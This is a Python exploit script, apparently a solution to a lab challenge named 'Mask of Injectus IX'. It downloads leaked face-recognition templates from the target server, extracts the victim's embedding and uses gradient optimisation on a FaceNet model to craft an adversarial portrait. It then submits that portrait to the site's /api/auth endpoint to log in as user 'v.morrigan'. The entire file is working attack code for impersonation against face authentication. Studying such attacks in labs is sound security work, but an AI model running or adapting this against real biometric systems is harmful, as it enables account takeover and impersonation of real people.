#!/usr/bin/env python3
"""Gera e testa um retrato adversarial no laboratório Mask of Injectus IX."""

import io
import json
import struct
import sys

import numpy as np
import requests
import torch
import torch.nn.functional as F
from facenet_pytorch import InceptionResnetV1, MTCNN
from PIL import Image


def main(base: str) -> None:
    base = base.rstrip("/")
    session = requests.Session()
    archive = base + "/static/archive/"

    def fetch(name: str) -> bytes:
        response = session.get(archive + name, timeout=30)
        response.raise_for_status()
        return response.content

    roster = json.loads(fetch("face_recognition_v3.metadata.json"))
    target_index = next(
        i for i, crew in enumerate(roster["templates"]) if crew["id"] == "v.morrigan"
    )
    data = io.BytesIO(fetch("face_recognition_v3.safetensors"))
    header_length = struct.unpack("<Q", data.read(8))[0]
    header = json.loads(data.read(header_length))
    spec = header["templates"]
    if spec["dtype"] != "F32" or spec["shape"] != [9, 512]:
        raise ValueError("Formato inesperado da matriz de vetores")
    vectors = np.frombuffer(data.read(), dtype="<f4").reshape(9, 512).copy()
    target = F.normalize(torch.tensor(vectors[target_index]).view(1, -1), dim=1)

    original = Image.open(io.BytesIO(fetch("legacy_manifest.png"))).convert("RGB")
    base_image = torch.tensor(np.array(original, dtype=np.float32) / 255)
    base_image = base_image.permute(2, 0, 1).unsqueeze(0)
    # A detecção local do rosto na digitalização abrange x=0..188, y=87..312.
    portrait = base_image[:, :, 87:312, 0:188].clone()
    patch = portrait.clone().detach().requires_grad_(True)

    torch.set_num_threads(4)
    model = InceptionResnetV1(pretrained="vggface2").eval()
    for parameter in model.parameters():
        parameter.requires_grad_(False)
    detector = MTCNN(image_size=160, margin=0, post_process=True)
    optimizer = torch.optim.Adam([patch], lr=0.025)

    for step in range(1, 41):
        optimizer.zero_grad()
        resized = F.interpolate(patch, size=(160, 160), mode="bilinear", align_corners=False)
        embedding = model((resized * 255 - 127.5) / 128)
        similarity = F.cosine_similarity(embedding, target).mean()
        distortion = ((patch - portrait) ** 2).mean()
        (-similarity + 0.4 * distortion).backward()
        optimizer.step()
        with torch.no_grad():
            patch.clamp_(0, 1)
            patch.copy_(torch.maximum(torch.minimum(patch, portrait + 0.25), portrait - 0.25))

        if step % 10:
            continue
        candidate = base_image.clone()
        candidate[:, :, 87:312, 0:188] = patch.detach()
        pixels = (candidate[0].permute(1, 2, 0).numpy() * 255).astype("uint8")
        image = Image.fromarray(pixels)
        face = detector(image)
        if face is None:
            print(f"Passo {step}: rosto não detectado; continuando")
            continue
        with torch.no_grad():
            score = float(F.cosine_similarity(model(face.unsqueeze(0)), target).item())
        print(f"Passo {step}: similaridade local {score:.4f}", flush=True)
        if score < 0.70:
            continue

        image.save("mask_candidate.png")
        buffer = io.BytesIO()
        image.save(buffer, format="PNG")
        response = session.post(
            base + "/api/auth",
            files={"photo": ("mask_candidate.png", buffer.getvalue(), "image/png")},
            timeout=30,
        )
        response.raise_for_status()
        result = response.json()
        print(json.dumps(result, indent=2, ensure_ascii=False), flush=True)
        if result.get("user", {}).get("id") == "v.morrigan" and result.get("ok"):
            return
    raise RuntimeError("A imagem não alcançou o limiar; ajuste a otimização e tente novamente")


if __name__ == "__main__":
    if len(sys.argv) != 2:
        raise SystemExit(f"Uso: {sys.argv[0]} http://<IP>")
    main(sys.argv[1])
